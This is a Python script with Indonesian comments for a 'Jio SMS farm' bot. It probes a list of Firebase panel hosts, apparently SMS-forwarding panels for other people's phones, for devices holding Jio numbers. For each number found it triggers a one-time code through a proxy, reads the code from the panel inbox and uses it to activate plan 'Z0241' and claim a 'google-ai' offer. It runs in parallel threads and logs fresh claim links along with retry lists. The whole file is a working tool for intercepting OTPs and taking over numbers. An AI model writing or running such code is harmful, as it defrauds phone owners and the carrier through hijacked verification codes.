#!/usr/bin/env python3
"""backup_jio_sms_bot.py — bot cadangan Jio SMS farm (tanpa CDP, murni HTTP jio_wire)

Cadangan standalone buat watch_jio/jio_gemini_v3: kalau Moli CDP :9335 mati
atau bot utama crash, jalankan ini. Semua langkah protocol lewat jio_wire
(probe_real / poll_real / claim chain Z0241 -> google-ai), output ke file
terpisah biar nggak nyampur sama hasil bot utama.

Usage:
  python3 backup_jio_sms_bot.py --panels firebase_panels_alive_4498.txt --probe-only
  python3 backup_jio_sms_bot.py --panels firebase_panels_alive_4498.txt --max 50 --workers 3

Flow per host:
  1. probe_real(host)      -> has_device + jio_numbers (panel HANGAT aja:
                              device nerusin SMS, inbox < live window)
  2. poll_real(num, host)  -> auto-fire OTP kalau session ilang, poll inbox,
                              freshness gate < 4 menit, validateOtp,
                              activate Z0241, claim google-ai (dalam jio_wire)
  3. kind hasil: fresh_link | already_exists | otp_timeout | error

Output (di folder script):
  backup_links.txt      [FRESH] link ...      <- yang ini buka/login Google
  backup_rejected.txt   [EXISTS] link ...     <- JANGAN dibuka, udah diklaim
  backup_requeue.txt    host|nomor|ts|pass2   <- bahan pass kedua
  backup_results.jsonl  telemetry per percobaan (probe + claim)

Env: JIO_PROXY wajib buat fire OTP dari VPS — sudah dibaca jio_wire dari .env
"""
import argparse
import json
import os
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import jio_wire as wire  # noqa: E402

BASE = os.path.dirname(os.path.abspath(__file__))
LINKS_F = os.path.join(BASE, "backup_links.txt")
REJ_F = os.path.join(BASE, "backup_rejected.txt")
REQUEUE_F = os.path.join(BASE, "backup_requeue.txt")
RESULT_F = os.path.join(BASE, "backup_results.jsonl")

_lock = threading.Lock()


def _append(path, line):
    with _lock:
        with open(path, "a") as fh:
            fh.write(line.rstrip("\n") + "\n")


def _ts():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def load_panels(path, maxn=0):
    hosts, seen = [], set()
    with open(path) as fh:
        for line in fh:
            h = line.strip().lower()
            if not h or h.startswith("#") or h in seen:
                continue
            seen.add(h)
            hosts.append(h)
            if maxn and len(hosts) >= maxn:
                break
    return hosts


def do_host(host):
    """Probe 1 host, farming semua nomor hangatnya. Return jumlah percobaan."""
    try:
        pr = wire.probe_real(host, "")
    except Exception as e:
        _append(RESULT_F, json.dumps(
            {"at": _ts(), "host": host, "kind": "probe_error", "detail": str(e)[:200]}))
        return 0
    _append(RESULT_F, json.dumps({"at": _ts(), "host": host, "kind": "probe", **pr}))
    if not pr.get("has_device"):
        return 0

    n = 0
    for num in pr.get("jio_numbers", []):
        try:
            res = wire.poll_real(num, host, "")
        except Exception as e:
            res = {"kind": "error", "detail": str(e)[:200]}
        rec = {"at": _ts(), "host": host, "number": num,
               **{k: v for k, v in res.items() if k != "otp"}}
        _append(RESULT_F, json.dumps(rec))
        kind = res.get("kind")
        if kind == "fresh_link":
            _append(LINKS_F, f"[FRESH] {res['link']} | {num} | {_ts()} | {host} | backup")
        elif kind == "already_exists":
            _append(REJ_F, f"[EXISTS] {res.get('detail', '')} | {num} | {_ts()} | {host}")
        elif kind == "otp_timeout":
            _append(REQUEUE_F, f"{host}|{num}|{_ts()}|pass2")
        n += 1
        time.sleep(wire.WORKER_RESCAN_GAP)
    return n


def main():
    ap = argparse.ArgumentParser(description="backup Jio SMS farm bot (jio_wire, no CDP)")
    ap.add_argument("--panels", required=True, help="file host, 1 per baris")
    ap.add_argument("--max", type=int, default=0, help="batasi jumlah host (0 = semua)")
    ap.add_argument("--workers", type=int, default=3, help="thread paralel (jaga rate)")
    ap.add_argument("--probe-only", action="store_true",
                    help="petakan panel hangat aja, jangan fire OTP")
    a = ap.parse_args()

    hosts = load_panels(a.panels, a.max)
    print(f"[{_ts()}] {len(hosts)} host dimuat | workers={a.workers} "
          f"| probe_only={a.probe_only}", flush=True)

    if a.probe_only:
        hot = 0
        for i, h in enumerate(hosts, 1):
            try:
                pr = wire.probe_real(h, "")
            except Exception as e:
                pr = {"has_device": False, "err": str(e)[:120]}
            _append(RESULT_F, json.dumps({"at": _ts(), "host": h, "kind": "probe", **pr}))
            if pr.get("has_device"):
                hot += 1
                print(f"  HOT  {h}  nomor={pr.get('jio_numbers')}", flush=True)
            if i % 25 == 0:
                print(f"[{_ts()}] {i}/{len(hosts)} diprobe, {hot} hangat", flush=True)
        print(f"[{_ts()}] selesai: {hot}/{len(hosts)} panel hangat "
              "(device aktif + inbox hangat)", flush=True)
        return

    done = tries = 0
    with ThreadPoolExecutor(max_workers=a.workers) as ex:
        futs = {ex.submit(do_host, h): h for h in hosts}
        for f in as_completed(futs):
            done += 1
            try:
                tries += f.result()
            except Exception as e:
                _append(RESULT_F, json.dumps(
                    {"at": _ts(), "host": futs[f], "kind": "crash", "detail": str(e)[:200]}))
            if done % 10 == 0:
                print(f"[{_ts()}] {done}/{len(hosts)} host selesai, {tries} percobaan",
                      flush=True)
    print(f"[{_ts()}] selesai | backup_links.txt (fresh) / backup_rejected.txt (exists) "
          "/ backup_requeue.txt (pass2)", flush=True)


if __name__ == "__main__":
    main()
